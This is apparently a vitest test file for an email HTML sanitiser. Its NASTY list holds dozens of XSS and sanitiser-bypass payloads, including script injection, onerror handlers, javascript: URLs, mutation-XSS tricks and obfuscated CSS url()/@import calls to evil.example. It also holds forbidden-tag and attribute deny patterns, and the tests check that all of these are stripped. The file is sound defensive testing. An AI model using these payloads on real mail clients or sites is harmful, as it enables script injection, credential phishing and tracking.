import { Parser } from "htmlparser2";
import { describe, expect, it } from "vitest";
import { parseMessage } from "~/features/inbound/server/parse-mail";
import { cleanHtml } from "~/features/mail-html/server/clean-html";

const clean = (html: string, remoteImages = false) =>
  cleanHtml(html, { remoteImages, inline: () => null });

/** Every tag, attribute and style of the clean mail, as a browser reads it. */
function parts(html: string) {
  const tags: string[] = [];
  const attributes: [string, string][] = [];
  let css = "";
  let inStyle = false;
  const parser = new Parser({
    onopentag(name, attribs) {
      tags.push(name);
      attributes.push(...Object.entries(attribs));
      inStyle = name === "style";
    },
    ontext(text) {
      if (inStyle) css += text;
    },
    onclosetag() {
      inStyle = false;
    },
  });
  parser.end(html);
  return { tags, attributes, css };
}

// Known ways around mail cleaners: scripts, handlers, broken tags, other namespaces, forms, frames,
// and every CSS way to call home.
const NASTY = [
  "<script>alert(1)</script>",
  "<scr<script>ipt>alert(1)</scr</script>ipt>",
  "<ScRiPt src=//evil.example/x.js></sCrIpT>",
  "<img src=x onerror=alert(1)>",
  '<img src="x" onerror = "alert(1)" >',
  "<img/src='x'/onerror=alert(1)>",
  "<body onload=alert(1)>hi</body>",
  "<svg onload=alert(1)><circle /></svg>",
  "<svg><script>alert(1)</script></svg>",
  '<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>',
  '<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">',
  '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;">',
  '<math><mi xlink:href="data:x,<script>alert(1)</script>"></mi></math>',
  '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
  '<title><a title="</title><img src=x onerror=alert(1)>">',
  "<textarea></textarea><img src=x onerror=alert(1)>",
  "<style></style><img src=x onerror=alert(1)></style>",
  '<a href="javascript:alert(1)">x</a>',
  '<a href=" java\nscript:alert(1)">x</a>',
  '<a href="&#106;avascript&colon;alert(1)">x</a>',
  '<a href="data:text/html,<script>alert(1)</script>">x</a>',
  '<a href="vbscript:msgbox(1)">x</a>',
  '<iframe src="https://evil.example"></iframe>',
  '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
  '<object data="https://evil.example/x.swf"></object><embed src="https://evil.example/x">',
  '<form action="https://evil.example"><input name="password"><button>Log in</button></form>',
  '<button formaction="https://evil.example">x</button><select autofocus onfocus=alert(1)><option>x</select>',
  '<base href="https://evil.example/"><a href="x">x</a>',
  '<meta http-equiv="refresh" content="0;url=https://evil.example">',
  '<link rel="stylesheet" href="https://evil.example/x.css"><link rel="prefetch" href="https://evil.example">',
  '<video src="https://evil.example/v" poster="https://evil.example/p"></video><audio src="https://evil.example/a">',
  '<picture><source srcset="https://evil.example/s"><img srcset="https://evil.example/s 2x"></picture>',
  '<table background="https://evil.example/b"><tr><td background="https://evil.example/b">x</td></tr></table>',
  '<div style="background:url(https://evil.example/b)">x</div>',
  '<div style="background:u\\72l(https://evil.example/b)">x</div>',
  '<div style="background:u/**/rl(https://evil.example/b)">x</div>',
  '<div style="background:\\75\\72\\6c(https://evil.example/b)">x</div>',
  "<div style=\"background-image:image-set('https://evil.example/b' 1x)\">x</div>",
  '<div style="list-style:URL (https://evil.example/b)">x</div>',
  '<div style="width:expression(alert(1));behavior:url(x.htc);-moz-binding:url(x)">x</div>',
  '<style>@import "https://evil.example/x.css"; @import url(https://evil.example/y.css);</style>',
  '<style>@\\69mport "https://evil.example/x.css"; p{color:red}</style>',
  "<style>@font-face{font-family:x;src:url(https://evil.example/f)}</style>",
  "<style>input[value^=a]{background:url(https://evil.example/a)}</style>",
  "<style>@import/**/'https://evil.example/x.css'</style>",
  '<img src="data:image/svg+xml;base64,PHN2Zy8+">',
  '<img src="//evil.example/pixel.gif" width="1">',
  '<img lowsrc="https://evil.example/x" dynsrc="https://evil.example/x">',
  '<a href="https://ok.example" ping="https://evil.example">x</a>',
];
const FORBIDDEN_TAGS =
  /^(script|iframe|object|embed|form|input|button|select|textarea|base|meta|link|svg|math|video|audio|source|picture|title|noscript|template)$/;

it("reads the text of a mail that is only HTML", async () => {
  const { text } = await parseMessage(
    Buffer.from(
      "Content-Type: text/html\r\n\r\n<style>p{}</style><p>Tere!</p><script>x</script><p>Hind on&nbsp;12</p>",
    ),
  );
  expect(text).toBe("Tere!\n\nHind on 12");
});

describe("cleanHtml", () => {
  it.each(NASTY)("takes the danger out of %s", (html) => {
    const { tags, attributes, css } = parts(clean(`<p>before</p>${html}`).html);
    expect(tags.filter((tag) => FORBIDDEN_TAGS.test(tag))).toEqual([]);
    for (const [name, value] of attributes) {
      expect(name).not.toMatch(
        /^on|srcset|srcdoc|action|background|poster|ping|lowsrc|dynsrc|xlink/,
      );
      expect(value).not.toMatch(/evil\.example/);
      if (name === "href") expect(value).toMatch(/^(https?:|mailto:|tel:)/);
      if (name === "src")
        expect(value).toMatch(/^data:image\/(png|jpe?g|gif|webp);/);
      if (name === "style")
        expect(value).not.toMatch(/url|image-set|expression|behavior|binding/i);
    }
    expect(css).not.toMatch(/evil\.example|url|@import/i);
  });

  it("keeps the look of a newsletter", () => {
    const { html } = clean(
      '<style>.big{font-size:24px}</style><table width="600" bgcolor="#fff"><tr><td align="center" style="color:#333;padding:8px" class="big">Jõululaat <a href="https://laat.example/?a=1&amp;b=2">Vaata</a></td></tr></table>',
    );
    expect(html).toContain(".big{font-size:24px}");
    expect(html).toContain('style="color:#333;padding:8px"');
    expect(html).toContain('href="https://laat.example/?a=1&amp;b=2"');
    expect(html).toContain('rel="noopener noreferrer nofollow"');
  });

  it("counts images from the web and lets them in only when asked", () => {
    const mail =
      '<img src="https://news.example/a.png" alt="Sale"><img src="http://news.example/pixel.gif">';
    expect(clean(mail).blocked).toBe(2);
    expect(clean(mail).html).not.toContain("news.example");
    expect(clean(mail).html).toContain('alt="Sale"');
    expect(clean(mail, true).html).toContain(
      'src="https://news.example/pixel.gif"',
    );
  });

  it("survives a mail nested very deep", () => {
    const started = Date.now();
    clean("<div>".repeat(50_000));
    expect(Date.now() - started).toBeLessThan(5000);
  });
});
